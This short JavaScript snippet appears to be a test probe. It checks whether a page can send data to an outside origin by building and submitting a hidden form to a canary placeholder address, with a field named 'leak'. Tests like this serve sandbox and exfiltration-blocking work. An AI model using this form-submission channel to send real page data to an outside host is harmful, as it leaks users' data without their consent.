// Form submission (GET and POST) to an external origin.
const f = document.createElement('form'); f.method = 'POST'; f.action = '__CANARY__/form';
const inp = document.createElement('input'); inp.name = 'leak'; inp.value = 'x'; f.appendChild(inp);
document.body.appendChild(f);
try { f.submit(); } catch (e) {}
